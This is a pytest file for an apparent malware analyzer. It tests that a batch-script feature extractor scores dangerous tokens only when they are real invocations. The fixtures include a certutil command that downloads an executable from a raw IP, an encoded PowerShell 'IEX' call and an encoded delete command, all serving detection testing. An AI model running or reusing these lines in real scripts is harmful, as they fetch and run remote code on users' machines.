"""A dangerous-token match is only a threat when it is an invocation.

The reference BAT wrapper reported 11 "PowerShell cmdlets" purely because the
file was named ``.bat``. Detection must be content-based, and a token in a
comment, string, help banner or file name must be recorded without scoring.
"""

from __future__ import annotations

from pathlib import Path

from malguard.analyzers.script.features import extract_script_features


def _features(tmp_path: Path, name: str, body: bytes):
    path = tmp_path / name
    path.write_bytes(body)
    return extract_script_features(path)


MIXED_BAT = (
    b"@echo off\r\n"
    b"rem certutil -decode payload.b64 payload.exe\r\n"
    b"echo \"certutil is documented here\"\r\n"
    b"certutil -urlcache -f http://93.184.216.34/p.exe p.exe\r\n"
    b"powershell -NoProfile -EncodedCommand SQBFAFgA\r\n"
)


def test_bat_wrapper_with_embedded_powershell_is_detected_from_content(
    tmp_path: Path,
) -> None:
    features = _features(tmp_path, "run_gui.bat", MIXED_BAT)

    assert features["script_language"] == "batch"
    assert 0.0 <= features["script_language_confidence"] <= 1.0
    assert features["script_language_evidence"]


def test_comment_string_and_filename_matches_do_not_count_as_invocations(
    tmp_path: Path,
) -> None:
    features = _features(tmp_path, "run_gui.bat", MIXED_BAT)

    # certutil: comment + string + one real invocation; powershell: one
    # invocation. Only the two invocations may score.
    assert features["dangerous_cmdlet_count"] == 2
    evidence = features["dangerous_cmdlet_evidence"]
    assert "certutil@" in evidence and "invocation" in evidence
    assert "comment" in evidence
    assert "string" in evidence


def test_windows_path_token_is_a_filename_not_an_invocation(tmp_path: Path) -> None:
    body = (
        b"@echo off\r\n"
        b"echo see C:\\tools\\certutil.bat for details\r\n"
    )
    features = _features(tmp_path, "notes.bat", body)

    assert features["dangerous_cmdlet_count"] == 0
    assert "filename" in features["dangerous_cmdlet_evidence"]


def test_help_text_and_encoded_payload_are_not_invocations(tmp_path: Path) -> None:
    body = (
        b"@echo off\r\n"
        b"echo certutil /?\r\n"
        b"powershell -enc del C:\\Windows\\Temp\\x\r\n"
    )
    features = _features(tmp_path, "help.bat", body)

    # powershell is the real invocation; the token inside the encoded payload
    # and the help banner must not add to the count.
    assert features["dangerous_cmdlet_count"] == 1
    evidence = features["dangerous_cmdlet_evidence"]
    assert "help" in evidence
    assert "encoded" in evidence
